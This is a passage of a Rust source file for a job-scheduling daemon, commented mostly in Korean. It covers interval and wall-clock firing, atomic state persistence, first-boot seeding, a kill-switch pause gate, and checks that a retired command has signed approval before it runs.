            let json = text.find('{').and_then(|a| text.rfind('}').filter(|b| *b >= a).map(|b| &text[a..=b]));
            let v = json.and_then(|j| serde_json::from_str::<serde_json::Value>(j).ok());
            let empty = |v: &serde_json::Value, k: &str| v.get(k).is_none_or(|h| h.as_array().is_some_and(|a| a.is_empty()));
            let ok = v.as_ref().is_some_and(|v| {
                v.get("hard_fail").and_then(|h| h.as_bool()) == Some(false)
                    && v.get("refs_hard_fail").and_then(|h| h.as_array()).is_some_and(|a| a.is_empty())
                    && empty(v, "chain_hard_fail")
                    && v.get("enqueue_failed").is_none_or(|e| e.is_null() || e.as_bool() == Some(false))
            });
            if ok {
                clean
            } else {
                not_clean
            }
        }
        // a built-in without an outcome reader here proves nothing - not clean (first principle: uncertain = delivered)
        _ => not_clean,
    }
}

/// ★S1-QUIET (RULING-S1-QUIET-01): routes a genuine built-in job's line for the seat `sid` through the class table before it is
/// delivered. Some(result) = written to the lane's seat-line ledger, not delivered; None = deliver as before.
fn seat_line_route(daemon: &Arc<Daemon>, job: &Job, sid: u64, text: &str) -> Option<String> {
    let key = seat_line_key(job)?;
    let role = if daemon.roles.lock().unwrap().get("master").copied() == Some(sid) { "master" } else { "other" };
    let outcome = builtin_outcome(&job.id, text);
    let state = crate::state::state_dir(&daemon.socket_path);
    match cys::seat_lines::ledger_or_deliver(&state, role, Some(&key), &outcome, text, &cys::surface_ref(sid), now_epoch()) {
        cys::seat_lines::Routed::Ledgered => {
            Some(format!("ledgered ({key}) for surface:{sid} - not delivered; in the seat-line ledger"))
        }
        cys::seat_lines::Routed::Deliver(_, Some(err)) => {
            eprintln!("[cysd] S1-QUIET {key}: seat-line ledger not written ({err}) - delivered as before");
            None
        }
        cys::seat_lines::Routed::Deliver(_, None) => None,
    }
}

/// `fire_push`·`fire_command` 의 반환을 다섯 갈래로 나눈다(순수 · 회귀 핀).
/// 판독 문안은 생산자 문안 그대로다 — `classify_fire_result_matches_producer_wording` 이 대조한다.
fn classify_fire_result(result: &Result<String, String>) -> JobResultKind {
    match result {
        // 상한 만료 문안은 **접두**로만 본다 — 실패한 명령의 stderr 꼬리에 "timed out" 이 섞여도
        // (예: curl) 그것은 명령 자신의 오류(error)다.
        Err(e)
            if e.starts_with("command timed out")
                || e.starts_with("launch-agent timed out")
                || e.starts_with("text_command 30초 타임아웃") =>
        {
            JobResultKind::Timeout
        }
        Err(_) => JobResultKind::Error,
        Ok(d) if d.starts_with("skipped:") => JobResultKind::Skipped,
        // ★review1 m7 FIX: 접두를 `"queued "`(공백 포함) 대신 `"queued"`(공백 없이)로 넓힌다 —
        // WP-B4(별도 워크트리 `wp41-B4`)가 `deliver_push`에 `"queued(modal) to …"`를 추가하면,
        // 통합 뒤 모달 우회 직접 push 결과 문안이 공백 없는 `queued(` 로 시작해 종전 `"queued "` 접두에
        // 걸리지 않고 `Ok(_) => Ok` 로 새어(정상 큐 적재가 "성공"으로 오분류) CSO 표시를 왜곡한다.
        // `"queued"` 로 넓혀도 그 뒤에 다른 생산자 문안이 없어 새 오분류가 생기지 않는다(아래 소스 핀).
        Ok(d) if d.starts_with("queued") || d.starts_with("fresh-launched and queued") => {
            JobResultKind::Queued
        }
        Ok(_) => JobResultKind::Ok,
    }
}

/// 상태 저장 — **원자쓰기(tmp+rename)** 로 반쪽 파일을 남기지 않는다(ensure_builtin_jobs 관례와 동일).
/// 종전 `fs::write` 는 create(성공)+write_all(실패) 사이에서 **0바이트 파일**을 남길 수 있었고,
/// 그 파일은 다음 tick 에 파싱 실패→손상 격리→재시드 루프의 씨앗이 됐다.
/// 반환값으로 성공 여부를 알린다(호출부가 '영속됐다'를 exists() 로 오판하지 않도록).
fn save_state(daemon: &Daemon, state: &ScheduleState) -> std::io::Result<()> {
    save_state_to(&state_path(daemon), state)
}

/// 경로 주입판(테스트 가능) — 위 함수의 본체.
fn save_state_to(path: &std::path::Path, state: &ScheduleState) -> std::io::Result<()> {
    let body = serde_json::to_string_pretty(state)
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))?;
    let tmp = path.with_extension("json.tmp");
    {
        use std::io::Write;
        let mut f = std::fs::File::create(&tmp)?;
        f.write_all(body.as_bytes())?;
        f.sync_all()?;
    }
    std::fs::rename(&tmp, path)
}

/// 주기 job 발화 판정 — 순수 함수(회귀 핀). 마지막 발화 후 every_minutes분 경과 시 true.
/// every_minutes None·0은 비활성(상시발화 방지). last_fired=0(최초)는 epoch 차가 커 즉시 발화.
fn interval_due(every_minutes: Option<u64>, last_fired: i64, now_ts: i64) -> bool {
    match every_minutes {
        // ★미래 last_fired 방어(감사 확정): 첫 부팅이 시각 동기화 전이라 벽시계가 미래로 튀면
        // 그 값이 박제되고, 시각이 교정된 뒤에는 `now - last` 가 영원히 음수라 **주기 잡이
        // 영구 침묵**한다. 미래 기록은 신뢰할 수 없으므로 즉시 만기로 취급해 리듬을 되찾는다.
        Some(m) if m > 0 => last_fired > now_ts || now_ts - last_fired >= (m as i64) * 60,
        _ => false,
    }
}

/// The tick loop's single decision for an `every_minutes` job: the interval rule, or - with `align` (S1-SUPERVISOR 19b,
/// RULING-S1-SUPERVISOR-02) - the wall-clock marks of the period.
fn job_interval_due(job: &Job, last_fired: i64, now_ts: i64) -> bool {
    if job.align {
        return interval_due_aligned(job.every_minutes, last_fired, now_ts);
    }
    interval_due(job.every_minutes, last_fired, now_ts)
}

/// Aligned periodic job - pure (pin): due when a wall-clock multiple of the period (epoch seconds) was crossed since the last
/// fire, i.e. at the first tick at or after each mark, whatever the boot phase. A future last_fired is due at once (the same
/// guard as `interval_due`: a stamp from a clock that stepped back would silence the job). None / 0 = inactive.
fn interval_due_aligned(every_minutes: Option<u64>, last_fired: i64, now_ts: i64) -> bool {
    match every_minutes {
        Some(m) if m > 0 => {
            let p = (m as i64) * 60;
            last_fired > now_ts || now_ts.div_euclid(p) > last_fired.div_euclid(p)
        }
        _ => false,
    }
}

/// 해당 날짜가 job의 실행 요일인가 + 그 날짜의 예정 시각(epoch)을 계산.
/// DST 모호/비존재 시각은 earliest로 보정 — 해당일 job이 무음 소멸하지 않는다.
fn schedule_for(job: &Job, date: chrono::NaiveDate) -> Option<i64> {
    if !job.days.is_empty() {
        let dow = match date.weekday() {
            chrono::Weekday::Mon => "mon",
            chrono::Weekday::Tue => "tue",
            chrono::Weekday::Wed => "wed",
            chrono::Weekday::Thu => "thu",
            chrono::Weekday::Fri => "fri",
            chrono::Weekday::Sat => "sat",
            chrono::Weekday::Sun => "sun",
        };
        if !job.days.iter().any(|d| d.eq_ignore_ascii_case(dow)) {
            return None;
        }
    }
    let t = NaiveTime::parse_from_str(job.time.as_deref()?, "%H:%M").ok()?;
    let dt = date.and_time(t);
    let local = Local.from_local_datetime(&dt);
    local
        .single()
        .or_else(|| local.earliest())
        .map(|d| d.timestamp())
}

pub fn spawn_scheduler(daemon: Arc<Daemon>) {
    tokio::spawn(async move {
        if let Some(jobs) = read_schedule_jobs_raw(&schedule_path()) {
            for (id, kind) in text_command_notes(&jobs) {
                daemon.bus.publish(
                    "schedule.warning",
                    "schedule",
                    None,
                    json!({"kind": kind, "job_id": id, "detail": text_command_note_detail(&id, kind)}),
                );
            }
        }
        loop {
            tokio::time::sleep(Duration::from_secs(TICK_SECS)).await;
            // 패닉 격리: 한 틱의 패닉이 scheduler 태스크를 죽여 하트비트 발화가
            // 데몬 수명 내내 조용히 멈추는 것을 막는다. (fire는 별도 태스크라 자체 격리)
            let tick = std::panic::AssertUnwindSafe(|| scheduler_tick(&daemon));
            if std::panic::catch_unwind(tick).is_err() {
                daemon.bus.publish(
                    "schedule.tick_panic",
                    "schedule",
                    None,
                    json!({"note": "scheduler tick panicked; continuing next tick"}),
                );
            }
        }
    });
}

/// scheduler 루프의 동기 틱 본문 — 패닉 격리 경계 안에서 호출된다.
fn scheduler_tick(daemon: &Arc<Daemon>) {
    // T4-15 kill-switch: pause 중에는 발화 동결 (재개 후 600초 초과분은 missed 처리)
    if daemon.paused.load(std::sync::atomic::Ordering::Relaxed) {
        return;
    }
    scheduler_tick_jobs(daemon, load_jobs_hot_reload()); // 핫 리로드: CLI가 schedule.json만 고치면 됨 · 이 틱이 유일한 데몬 writer 자리다
}

/// The tick with its job list given. Paused check is the caller's.
fn scheduler_tick_jobs(daemon: &Arc<Daemon>, jobs: Vec<Job>) {
    // CEO A6848 row 10: a job this daemon may not run is not looked at here, so no "already run" clock is written for it
    // (a base beside this daemon reads the same state file). One line says so.
    let (held, jobs): (Vec<Job>, Vec<Job>) = jobs.into_iter().partition(|j| base_only_blocked(j, &daemon.socket_path));
    static SAID: std::sync::Once = std::sync::Once::new();
    if !held.is_empty() {
        SAID.call_once(|| {
            let ids: Vec<&str> = held.iter().map(|j| j.id.as_str()).collect();
            eprintln!("[cysd] schedule: not on the base socket, holding back {}", ids.join(", "));
            daemon.bus.publish("schedule.skipped", "schedule", None,
                json!({"job_ids": ids, "why": "base_only jobs held back: this daemon is not on the base socket (T9, B-056)"}));
        });
    }
    if jobs.is_empty() {
        return;
    }
    let now = Local::now();
    let now_ts = now.timestamp();
    let mut state = load_state(daemon);
    state.schema_version = SCHEDULE_STATE_VERSION; // 구파일(0) → 현재 버전 스탬프(다음 save 시 영속)
    // ★디스크 쓰기가 실패해도 간격을 지키도록 메모리 기록을 먼저 덮는다(mem_last_fired 주석 참조).
    mem_merge_into(&mut state);
    let mut dirty = false;
    // ★P2-2 ⑥(완전 초기화 시뮬레이션 확정 2026-08-16): 상태 파일이 **없는 첫 가동**(신규 설치·
    // 완전 초기화 직후)에는 last_fired 가 0이라 전 주기 잡의 만기가 **동시에** 성립한다. 그러면
    // ①마스터가 있으면 6h·24h·주간 잡이 한꺼번에 주입돼 갓 각성한 마스터를 큐로 덮치고(폭주 결함군)
    // ②마스터가 없으면 `if_absent: skip` 으로 전부 소인돼 다음 주기까지 침묵한다 — 어느 쪽도 의도가
    // 아니다. 첫 가동에는 시계를 **지금**으로 맞춰 다음 주기부터 정상 리듬을 타게 한다.
    // 실패 방향: 첫 주기 1회가 늦어질 뿐(보고성 잡이라 무해). 상태 파일이 있으면 전혀 관여하지 않는다.
    // ★★fail-safe 방향 고정(부트 체인 불가침): 시드를 **디스크에 남기지 못하면 채택하지 않는다**.
    // 이 순서가 계약인 이유 — 시드를 메모리에만 적용하고 save_state 가 실패하면(디스크 가득참·
    // 권한·경로 소실) 매 tick 이 다시 "첫 가동"으로 보여 last_fired 가 영원히 now 로 리셋되고,
    // 그러면 **주기 자가치유 잡이 영영 발화하지 않는다**(무발화 침묵 = 마스터가 바보가 되는 그 결함).
    // 저장 실패 시에는 종전 의미(last_fired=0 → 즉시 만기)로 되돌린다: 잡이 한 번에 몰리는 쪽이
    // 영원히 안 도는 쪽보다 **압도적으로 덜 위험하다**(전자는 시끄럽고 후자는 조용히 죽는다).
    // ★손상 격리를 '첫 가동'으로 오인하지 않는다(감사 확정): load_state 가 손상본을
    // `<name>.corrupt-<epoch>` 로 rename 하면 원본 자리가 비어 '처음'처럼 보인다. 그 상태에서
    // 시드하면 **몇 달 된 기계의 전 주기 잡 시계가 통째로 리셋**되고 로그도 거짓말을 한다.
    // 격리 흔적(형제 .corrupt-* 파일)이 하나라도 있으면 첫 가동이 아니다.
    let had_corrupt = state_path(daemon)
        .parent()
        .and_then(|d| std::fs::read_dir(d).ok())
        .map(|rd| {
            rd.flatten().any(|e| {
                e.file_name()
                    .to_string_lossy()
                    .starts_with("schedule_state.json.corrupt-")
            })
        })
        .unwrap_or(false);
    if state.last_fired.is_empty() && !state_path(daemon).exists() && !had_corrupt {
        let mut seeded: HashMap<String, i64> = HashMap::new();
        for job in jobs.iter().filter(|j| j.every_minutes.is_some()) {
            // ★복구 소스를 만드는 잡(phoenix 세대 스냅샷)은 **시드하지 않는다** — 시드하면
            // 첫 6시간 동안 롤백 세대가 0이라, 그 사이 손상되면 치유 소스가 아예 없다.
            // 한 잡이 부팅 직후 1회 도는 것은 '몰림'이 아니다(동시 만기 방지가 목적이었다).
            if job.id.starts_with("phoenix-snapshot") {
                continue;
            }
            seeded.insert(job.id.clone(), now_ts);
        }
        if !seeded.is_empty() {
            // ★시드는 **메모리에 먼저** 박는다 — 디스크 성패와 무관하게 이 프로세스에서는
            // 재시드가 다시 일어나지 않는다(재시드 루프 = 주기 잡 영구 침묵의 원인).
            for (k, v) in &seeded {
                mem_record(k, *v);
            }
            state.last_fired = seeded;
            let probe = ScheduleState {
                schema_version: SCHEDULE_STATE_VERSION,
                last_fired: state.last_fired.clone(),
            };
            match save_state(daemon, &probe) {
                Ok(()) => eprintln!(
                    "[cysd] schedule: 첫 가동 — 주기 잡 {}개의 기준 시각을 now 로 초기화(동시 만기 방지)",
                    state.last_fired.len()
                ),
                Err(e) => eprintln!(
                    "[cysd] schedule: 첫 가동 시드 영속 실패({}: {e}) — 메모리 기록으로 간격을 유지한다\
                     (데몬 재시작 전까지 유효). 디스크 쓰기 문제를 해결하라.",
                    state_path(daemon).display()
                ),
            }
        }
    }
    let today = now.date_naive();
    for job in jobs {
        // 주기(every_minutes) job: 마지막 발화 후 N분 경과 시 반복 발화 (master 5분 보고 하트비트).
        // at·time보다 먼저 평가하고, 처리 후 다음 job으로 (배타).
        // 재시작 안전성: last_fired는 발화 직후 기록되고 dirty 시 save_state로 영속된다.
        // save_state 직전 비정상 종료 시 재시작 후 1회 추가 발화가 가능하나, 보고성 job은
        // 중복 발화를 허용한다(누락이 더 해롭다 — '보고가 한 번 더'는 무해).
        if job.every_minutes.is_some() {
            let last = state.last_fired.get(&job.id).copied().unwrap_or(0);
            if job_interval_due(&job, last, now_ts) {
                state.last_fired.insert(job.id.clone(), now_ts);
                mem_record(&job.id, now_ts); // 디스크 실패해도 다음 tick 이 간격을 지킨다.
                dirty = true;
                let d = Arc::clone(daemon);
                let j = job.clone();
                tokio::spawn(async move { fire(d, j).await });
            }
            continue;
        }
        // T3-10 원샷(at) job: 도달 시 1회 발화 후 파일에서 제거
        if let Some(at) = job.at {
            if now_ts < at {
                continue;
            }
            if state.last_fired.get(&job.id).copied().unwrap_or(0) >= at {
                continue;
            }
            state.last_fired.insert(job.id.clone(), at);
            dirty = true;
            if now_ts - at > MISS_WINDOW_SECS {
                daemon.bus.publish(
                    "schedule.missed",
                    "schedule",
                    None,
                    json!({"job_id": job.id, "scheduled_at": at, "late_secs": now_ts - at}),
                );
            } else {
                let d = Arc::clone(daemon);
                let j = job.clone();
                tokio::spawn(async move { fire(d, j).await });
            }
            remove_job_from_file(&job.id);
            continue;
        }
        // 어제 인스턴스도 평가 — 자정 경계에서 전날 미처리분이
        // fire도 schedule.missed도 없이 무음 소멸하는 것을 막는다
        let mut dates = vec![today];
        if let Some(yesterday) = today.pred_opt() {
            dates.insert(0, yesterday);
        }
        for date in dates {
            let Some(sched_ts) = schedule_for(&job, date) else {
                continue;
            };
            if now_ts < sched_ts {
                continue;
            }
            if state.last_fired.get(&job.id).copied().unwrap_or(0) >= sched_ts {
                continue; // 이미 처리
            }
            state.last_fired.insert(job.id.clone(), sched_ts);
            dirty = true;
            if now_ts - sched_ts > MISS_WINDOW_SECS {
                daemon.bus.publish(
                    "schedule.missed",
                    "schedule",
                    None,
                    json!({"job_id": job.id, "scheduled_at": sched_ts,
                                   "late_secs": now_ts - sched_ts}),
                );
                continue;
            }
            let d = Arc::clone(daemon);
            let job = job.clone();
            tokio::spawn(async move { fire(d, job).await });
        }
    }
    if dirty {
        if let Err(e) = save_state(daemon, &state) {
            // 조용히 삼키지 않는다 — 이 실패가 지속되면 재시작 시 간격이 초기화된다.
            eprintln!("[cysd] schedule: 상태 저장 실패({e}) — 메모리 기록으로 계속 진행");
        }
    }
}

/// 원샷 잡 제거의 **순수 코어**(회귀 핀 대상).
///
/// ★(0.14.31 · 수렴 R2 · triage X8 잔여) 이 자리는 **원시 JSON 을 되쓰는** 경로다 — 남은 잡을
/// 읽은 그대로 쓰면 운영자가 손으로 넣은 `action:"push" + via_queue:true` 가 디스크에 그대로
/// 다시 영속된다(원샷 잡 하나가 끝날 때마다). 강등된 구 데몬은 그 표현을 `push` 로 읽고 큐
/// 준비 게이트를 통째 우회해 직접 주입한다. 쓰기 전에 같은 정규형으로 접는다.
fn drop_job_and_canonicalize(root: &mut serde_json::Value, job_id: &str) {
    if let Some(arr) = root["jobs"].as_array_mut() {
        arr.retain(|j| j["id"].as_str() != Some(job_id));
        canonicalize_stored_queue_actions(arr);
    }
}

/// T3-10: 처리 완료된 원샷 job을 schedule.json에서 제거 (영구 잔존 차단)
fn remove_job_from_file(job_id: &str) {
    remove_job_from_file_at(&schedule_path(), job_id);
}

/// 경로 주입판 — ★(성찰 A11) writer 잠금 아래에서 읽고·빼고·쓴다(읽기와 치환 사이의 CLI 추가 보존).
fn remove_job_from_file_at(path: &std::path::Path, job_id: &str) {
    remove_job_from_file_at_read(path, job_id, &|p| std::fs::read(p));
}
fn remove_job_from_file_at_read(path: &std::path::Path, job_id: &str, read: &ScheduleReader<'_>) {
    remove_job_from_file_at_access(path, job_id, read, &ScheduleFileLock::acquire)
}
fn remove_job_from_file_at_access(path: &std::path::Path, job_id: &str, read: &ScheduleReader<'_>, acquire: &ScheduleAcquirer<'_>) {
    let result = (|| -> Result<(), ScheduleRefusal> {
        let _lock = acquire(path).ok_or_else(|| ScheduleRefusal::named("lock_unavailable"))?;
        let Some(mut root) = read_schedule_root(path, read)? else { return Ok(()) };
        drop_job_and_canonicalize(&mut root, job_id);
        if !write_schedule_atomic(path, &root) { return Err(ScheduleRefusal::named("write_failed")); }
        Ok(())
    })();
    if let Err(error) = result { report_schedule_refusal("remove", &error); }
}

/// ★(0.14.42 · R3SH-5 ②) 동결로 끝난 원샷 잡을 파일에 되돌린다(`at + 1`). 같은 id 가 이미 있으면(사람이 다시 넣음) 손대지
/// 않는다. 원샷이 아니면 무동작. 실패는 이벤트로 드러낸다(침묵 금지).
fn requeue_oneshot_after_frozen(daemon: &Arc<Daemon>, job: &Job) {
    requeue_oneshot_after_frozen_at(daemon, &schedule_path(), job)
}

fn requeue_oneshot_after_frozen_at(daemon: &Arc<Daemon>, path: &std::path::Path, job: &Job) {
    requeue_oneshot_after_frozen_at_read(daemon, path, job, &|p| std::fs::read(p));
}
fn requeue_oneshot_after_frozen_at_read(daemon: &Arc<Daemon>, path: &std::path::Path, job: &Job, read: &ScheduleReader<'_>) {
    requeue_oneshot_after_frozen_at_access(daemon, path, job, read, &ScheduleFileLock::acquire)
}
fn requeue_oneshot_after_frozen_at_access(daemon: &Arc<Daemon>, path: &std::path::Path, job: &Job, read: &ScheduleReader<'_>, acquire: &ScheduleAcquirer<'_>) {
    let Some(at) = job.at else { return };
    if job.every_minutes.is_some_and(|m| m > 0) {
        return;
    }
    let mut back = job.clone();
    back.at = Some(at.saturating_add(1));
    let result = (|| -> Result<(), ScheduleRefusal> {
        let _lock = acquire(path).ok_or_else(|| ScheduleRefusal::named("lock_unavailable"))?;
        let mut root = read_schedule_root(path, read)?.unwrap_or_else(|| json!({"jobs": []}));
        if root.get("jobs").is_none() {
            root.as_object_mut().expect("validated root").insert("jobs".to_string(), json!([]));
        }
        let arr = root["jobs"].as_array_mut().expect("validated jobs");
        if arr.iter().any(|j| j["id"].as_str() == Some(back.id.as_str())) { return Ok(()) }
        arr.push(serde_json::to_value(&back).map_err(|_| ScheduleRefusal::named("serialize_failed"))?);
        canonicalize_stored_queue_actions(arr);
        if !write_schedule_atomic(path, &root) { return Err(ScheduleRefusal::named("write_failed")); }
        Ok(())
    })();
    let ok = result.is_ok();
    let refusal = result.as_ref().err();
    if let Some(error) = refusal { report_schedule_refusal("requeue", error); }

    daemon.bus.publish(
        "schedule.oneshot_requeued",
        "schedule",
        None,
        json!({"job_id": job.id, "at": back.at, "ok": ok,
               "reason": refusal.map(|e| e.reason), "io_kind": refusal.and_then(|e| e.io_kind).map(|k| format!("{k:?}")),
               "raw_os_error": refusal.and_then(|e| e.raw_os_error),
               "note": if ok { "kill-switch 경합으로 동결된 원샷을 파일에 되돌렸다 — 해제 뒤 다음 틱이 다시 발화한다" }
                       else { "동결된 원샷을 파일에 되돌리지 못했다(잠금·쓰기 실패) — 이 wake 는 다시 오지 않는다 · 수동 재등록 필요" }}),
    );
}

/// 즉시 발화 (CLI `schedule run-now` — 검증용, last_fired 갱신 없음)
pub fn run_now(daemon: &Arc<Daemon>, job_id: &str) -> Result<(), String> {
    // T4-15 kill-switch: pause 중에는 즉발도 동결 — scheduler_tick과 동일한 게이트.
    // run_now는 fire()로 동일한 스케줄 발화(에이전트 stdin 주입·fresh surface 기동)를
    // 수행하므로, 이 경로만 게이트가 없으면 kill-switch가 비대칭으로 뚫린다.
    // RPC 호출이라 무음 return 대신 거절 사유를 caller에 알린다.
    if daemon.paused.load(std::sync::atomic::Ordering::Relaxed) {
        return Err("paused: kill-switch engaged (system.resume to re-enable firing)".to_string());
    }
    let job = load_jobs()
        .into_iter()
        .find(|j| j.id == job_id)
        .ok_or_else(|| format!("no job '{job_id}' in {}", schedule_path().display()))?;
    let d = Arc::clone(daemon);
    tokio::spawn(async move { fire(d, job).await });
    Ok(())
}

/// ★T9(R3-P03-3): base 전용 잡의 부서 데몬 발화 차단 판정(순수 — 회귀 핀 대상).
/// fire() 진입부가 유일 관문인 이유: scheduler_tick·run_now·핫리로드·파일 복제(부서 팩에
/// builtin 이 복제 기록되는 기지 소음) 전 경로가 fire 로 수렴한다 — ensure/seed 시점 가드로는
/// cys-dept 미경유 재기동(클라이언트 autostart)을 막지 못한다. 셸 env 가드([ -n "$CYS_SOCKET" ])
/// 는 판별자로 부적격(GUI ensure_daemon 이 base cysd 를 env_remove 없이 스폰) — 판별은
/// 데몬 자신의 socket_path(is_dept_socket) 하나다.
fn base_only_blocked(job: &Job, socket_path: &std::path::Path) -> bool {
    job.base_only && !cys::is_base_socket(socket_path)
}

async fn fire(daemon: Arc<Daemon>, job: Job) {
    // ★T9 단일 관문: base_only 잡이 부서 소켓 데몬에서 발화하려 하면 skip + 사유 이벤트 1줄.
    // (예: 상비편성 심박이 부서 데몬에서 돌면 전 부서 이중 ensure — 단일소유 위반.)
    if base_only_blocked(&job, &daemon.socket_path) {
        daemon.bus.publish(
            "schedule.skipped",
            "schedule",
            None,
            json!({"job_id": job.id, "why": "base_only job held back: this daemon is not on the base socket (T9, B-056)"}),
        );
        record_job_result(&job.id, JobResultKind::Skipped, "base_only job: not the base socket");
        return;
    }
    if matches!(job.action.as_str(), "push" | ACTION_PUSH_QUEUED)
        && job.to.is_some()
        && job.text_command.as_deref().is_some_and(retired_text_command_confirmed_unapproved)
    {
        daemon.bus.publish(
            "schedule.skipped",
            "schedule",
            None,
            json!({"job_id": job.id, "why": format!(
                "은퇴한 시드 문구 — 서명 승인이 없어 실행하지 않는다(오류로 세지 않는다). 돌리려면 서명 승인 · 지우려면 cys schedule remove {}",
                job.id
            )}),
        );
        record_job_result(&job.id, JobResultKind::Skipped, "은퇴한 시드 문구 — 승인 없음 확인");
        return;
    }
    let result = match job.action.as_str() {
        // ★(0.14.31 · 리뷰 R1 · codex blocking) `push_queued` 는 **큐 경유가 계약인 push** 다.
        //   `action:"push"` + `via_queue:true` 로만 표현하면 구 데몬(강등·롤백)이 미지 필드를
        //   무시하고 **직접 주입**한다 — 초안·승인 대기 화면에 글자와 Return 이 꽂힌다.
        //   구 데몬은 이 action 을 모르므로 `unknown action` 으로 **거절**한다(주입 0 · 안전 방향).
        "push" | ACTION_PUSH_QUEUED => fire_push(&daemon, &job).await,
        "command" => fire_command(&daemon, &job).await,
        other => Err(format!("unknown action '{other}'")),
    };
    // ★(0.14.42 · R3SH-5 ②) 틱의 pause 확인과 push 사이에 kill-switch 가 켜져 원샷(`at`)이 동결로 끝났다 — 그 잡은 틱이
    //   이미 파일에서 지웠으므로 여기서 끝내면 pause 를 풀어도 되살아나지 않는다(자기 예약 wake 유실). 파일에 되돌려
    //   해제 뒤 다음 틱이 다시 발화하게 한다(at+1 — 틱의 메모리 기록 `last_fired ≥ at` 을 넘기기 위한 1초).
    //   pause 로 덮인 원샷의 종전 규약(해제 뒤 발화 · MISS_WINDOW 넘으면 missed)과 같아진다.
    if matches!(&result, Err(e) if e == SCHEDULE_FROZEN_ERR) {
        requeue_oneshot_after_frozen(&daemon, &job);
    }
    // ★U4-B2① 결과 원장(메모리 전용) — 이벤트 발행과 독립으로 남는다(이벤트는 흘러가 사라진다).
    let kind = classify_fire_result(&result);
    match &result {
        Ok(d) | Err(d) => record_job_result(&job.id, kind, d),
    }
    match result {
        Ok(detail) => daemon.bus.publish(
            "schedule.fired",
            "schedule",
            None,
            json!({"job_id": job.id, "action": job.action, "detail": detail, "at": now_epoch()}),
        ),
        Err(e) => daemon.bus.publish(
            "schedule.error",
            "schedule",
            None,
            json!({"job_id": job.id, "error": e}),
        ),
    }
}

/// fresh surface를 발화 후 자동 close하기까지의 TTL(초)을 결정한다.
/// - close_after_secs 명시 → 그 값 우선(0 포함 — 운영자 의도 존중)
/// - 미설정 + 반복 job(time 또는 every_minutes) → 누수 차단 기본 TTL (반복 발화는 surface가
///   단조 누적되므로 회수 트리거 부재 시 자동 close 필요). at이 None인 모든 반복형에 적용된다.
/// - 미설정 + 원샷(at) job → None (1회뿐이라 무한 누적 없음 — 기존 동작 보존)
fn effective_close_ttl(job: &Job) -> Option<u64> {
    if let Some(ttl) = job.close_after_secs {
        // ★(0.14.31 · 독립 판정 triage X9) **큐 경유 배달은 준비 게이트를 기다린다.**
        //   `close_after_secs: 0` 은 그대로 `Some(0)` 이라 회수 타이머가 배달 게이트가 열리기
        //   전에 돌고, `close_surface` 는 활성 큐를 폐기한다(governance `drain_active_except_inflight`)
        //   — 적재된 일감이 배달 전에 사라진다. 큐가 계약인 잡에는 **하한**을 둔다: 회수가
        //   배달 시도보다 앞설 수 없게 만드는 최소 창이다(운영자의 0 은 "가능한 한 빨리" 이지
        //   "배달 전에" 가 아니다). 처분이 정해질 때까지의 실제 유예는 호출부가 따로 진다.
        if job.uses_queue() {
            return Some(ttl.max(QUEUED_CLOSE_MIN_TTL_SECS));
        }
        return Some(ttl);
    }
    if job.at.is_none() {
        return Some(FRESH_RECURRING_DEFAULT_TTL_SECS);
    }
    None
}

/// R-CLI-4: text_command 실행 前 게이트용 — 코드 소유 built-in 잡의 text_command와 정확히
/// 일치하는가(순수·회귀 핀). built-in 문자열이 조금이라도 변조되면 false로 떨어진다.
fn is_trusted_builtin_text_command(cmd: &str) -> bool {
    builtin_jobs()
        .iter()
        .any(|j| j.get("text_command").and_then(|v| v.as_str()) == Some(cmd))
}

fn is_retired_seed_text_command(cmd: &str) -> bool {
    #[cfg(test)]
    if TEST_RETIRED_SEED_TEXT_COMMANDS
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .iter()
        .any(|text| text == cmd)
    {
        return true;
    }
    RETIRED_SEED_TEXT_COMMANDS.iter().any(|(_, text)| *text == cmd)
}

// approval.rs 의 store_root·ttl_records_path·records_path 와 같은 경로 규칙이다.
// 그쪽 경로가 바뀌면 여기도 본다 · approval_store_raw_paths_match_where_approval_saves 시험이 묶는다.
fn approval_store_raw_paths() -> (PathBuf /* ttl */, PathBuf /* main */) {
    let root = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    #[cfg(test)]
    let root = crate::approval::tests::store_root_override().unwrap_or(root);
    let cys = root.join(".cys");
    (cys.join("approvals-ttl.json"), cys.join("approvals.json"))
}

fn read_approval_raw(path: &std::path::Path) -> Result<Option<Vec<u8>>, ()> {
    match std::fs::read(path) {
        Ok(raw) => Ok(Some(raw)),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(_) => Err(()),
    }
}

fn approval_raw_has_prefix_trace(raw: Option<&[u8]>, toks: &[String]) -> Result<bool, ()> {
    let Some(raw) = raw else { return Ok(false); };
    let content = std::str::from_utf8(raw).map_err(|_| ())?;
    if content.trim().is_empty() {
        return Ok(false);
    }
    // 승인 로더와 같은 디코더(F7): 로더가 거부하는 바이트는 '흔적 없음'이 아니라 오류다.
    let records = crate::approval::decode_records_text(content).map_err(|_| ())?;
    let mut has_trace = false;
    for record in records {
        let prefix = record.command_prefix;
        // 빈 접두는 approval.rs matches_ctx 에서도 매칭을 거부한다.
        has_trace |= !prefix.is_empty()
            && toks.get(..prefix.len()).is_some_and(|head| head == prefix.as_slice());
    }
    Ok(has_trace)
}

#[cfg(test)]
static TEST_AFTER_FIRST_TTL_READ: std::sync::Mutex<Option<Box<dyn FnMut() + Send>>> =
    std::sync::Mutex::new(None);

// 모르면 false = 종전 경로(거부 + schedule.error). 건너뜀은 두 저장소 원자료를 두 번 읽어
// 같았고 어느 쪽에도 이 명령의 접두 흔적이 없을 때만이다. 병합 결과는 같은 ID 의 TTL 이
// main 을 가리므로(F1) 흔적 판정에 쓰지 않는다. 두 파일은 따로 원자적으로 쓰인다(F2).
// 폴더·환경이 달라 지금은 통과하지 못하는 승인도 흔적이다(접두 비교는 approval.rs
// matches_ctx 와 같은 식이다 · 그쪽을 고치면 여기도 본다). 네 판독 사이 ABA 쓰기는 못 잡는다.
fn retired_text_command_confirmed_unapproved(cmd: &str) -> bool {
    if !is_retired_seed_text_command(cmd) || is_trusted_builtin_text_command(cmd) {
        return false;
    }
    let Some(_secret) = crate::approval::signing_secret() else {
        return false;
    };
    if crate::approval::try_load_records().is_err() {
        return false;
    }
    let Some(toks) = crate::approval::tokenize(cmd) else { return false; };
    let (ttl_path, main_path) = approval_store_raw_paths();
    let Ok(ttl1) = read_approval_raw(&ttl_path) else { return false; };
    #[cfg(test)]
    {
